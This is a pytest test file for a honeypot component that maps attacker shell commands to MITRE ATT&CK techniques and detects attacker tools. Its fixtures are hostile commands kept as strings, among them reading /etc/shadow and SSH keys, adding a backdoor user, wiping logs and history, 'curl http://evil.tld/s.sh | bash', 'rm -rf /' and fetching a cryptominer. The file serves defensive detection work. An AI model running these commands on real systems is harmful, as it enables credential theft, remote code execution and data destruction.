"""Tests for MITRE ATT&CK mapping."""

import pytest

from honeymind.intelligence.attack_mapper import (
    TACTIC_ORDER,
    TECHNIQUES,
    AttackMapper,
)


@pytest.fixture
def mapper():
    return AttackMapper()


def ids(matches):
    return {m.technique.id for m in matches}


class TestCatalogue:
    def test_every_technique_has_a_valid_tactic(self):
        for t in TECHNIQUES.values():
            assert t.tactic in TACTIC_ORDER, f"{t.id} has tactic {t.tactic!r}"

    def test_technique_ids_are_well_formed(self):
        import re

        for tid in TECHNIQUES:
            assert re.fullmatch(r"T\d{4}(\.\d{3})?", tid), tid

    def test_urls_render_sub_techniques_correctly(self):
        assert TECHNIQUES["T1003.008"].url.endswith("/T1003/008/")
        assert TECHNIQUES["T1033"].url.endswith("/T1033/")

    def test_weights_are_in_range(self):
        assert all(0 <= t.weight <= 10 for t in TECHNIQUES.values())


class TestMapping:
    @pytest.mark.parametrize(
        "command,expected",
        [
            ("whoami", "T1033"),
            ("uname -a", "T1082"),
            ("ifconfig", "T1016"),
            ("netstat -tulpn", "T1049"),
            ("ps aux", "T1057"),
            ("cat /etc/passwd", "T1087.001"),
            ("cat /etc/shadow", "T1003.008"),
            ("cat ~/.bash_history", "T1552.003"),
            ("cat ~/.ssh/id_rsa", "T1552.004"),
            ("find / -perm -4000", "T1548.001"),
            ("sudo su", "T1548.003"),
            ("crontab -e", "T1053.003"),
            ("useradd backdoor", "T1136.001"),
            ("iptables -F", "T1562.004"),
            ("history -c", "T1070.003"),
            ("nmap -sV 10.0.0.0/24", "T1046"),
            ("wget http://evil.tld/x.sh", "T1105"),
            ("ssh deploy@10.0.3.51", "T1021.004"),
            ("tar czf loot.tar.gz /var/www", "T1560.001"),
        ],
    )
    def test_command_maps_to_expected_technique(self, mapper, command, expected):
        assert expected in ids(mapper.map_command(command))

    def test_multi_technique_command(self, mapper):
        """One command can legitimately imply several techniques."""
        got = ids(mapper.map_command("curl http://evil.tld/s.sh | bash"))
        assert {"T1105", "T1059.004"}.issubset(got)

    def test_benign_command_maps_to_nothing(self, mapper):
        assert mapper.map_command("echo hello") == []

    def test_empty_command_is_safe(self, mapper):
        assert mapper.map_command("") == []


class TestPrecision:
    """False positives inflate risk scores, so they matter as much as recall."""

    def test_log_deletion_is_not_data_destruction(self, mapper):
        got = ids(mapper.map_command("rm -rf /var/log/auth.log"))
        assert "T1070.002" in got
        assert "T1485" not in got, "log tampering must not read as destruction"

    def test_root_wipe_is_data_destruction(self, mapper):
        assert "T1485" in ids(mapper.map_command("rm -rf /"))

    def test_grepping_for_a_keyword_is_not_an_injection(self, mapper):
        # `grep` over logs is ordinary admin work, not credential access
        # unless it targets secrets.
        got = ids(mapper.map_command("grep -i error /var/log/syslog"))
        assert "T1552.001" not in got


class TestSessionAnalysis:
    def test_coverage_reports_rule_hit_rate(self, mapper):
        cmds = ["whoami", "uname -a", "echo hi", "cat /etc/shadow"]
        cov = mapper.coverage(cmds)
        assert cov["total_commands"] == 4
        assert cov["rule_mapped"] == 3
        assert cov["unmapped"] == 1
        assert cov["rule_coverage_pct"] == 75.0

    def test_unmapped_commands_are_returned_for_the_llm(self, mapper):
        _, unmapped = mapper.map_session(["whoami", "echo hello"])
        assert unmapped == ["echo hello"]

    def test_tactics_are_returned_in_kill_chain_order(self, mapper):
        matches, _ = mapper.map_session(["rm -rf /", "whoami", "cat /etc/shadow"])
        tactics = mapper.tactics_covered(matches)
        assert tactics.index("Discovery") < tactics.index("Impact")

    def test_kill_chain_deduplicates_but_keeps_order(self, mapper):
        matches, _ = mapper.map_session(["whoami", "id", "uname -a"])
        chain = mapper.kill_chain(matches)
        assert [c.technique.id for c in chain] == ["T1033", "T1082"]

    @pytest.mark.parametrize(
        "command,tool",
        [
            ("nmap -sV 10.0.0.1", "nmap"),
            ("./linpeas.sh", "LinPEAS"),
            ("hydra -l root -P list.txt ssh://x", "Hydra"),
            ("curl http://x/xmrig -o /tmp/.x", "XMRig (cryptominer)"),
        ],
    )
    def test_tool_detection(self, mapper, command, tool):
        assert tool in mapper.detect_tools([command])
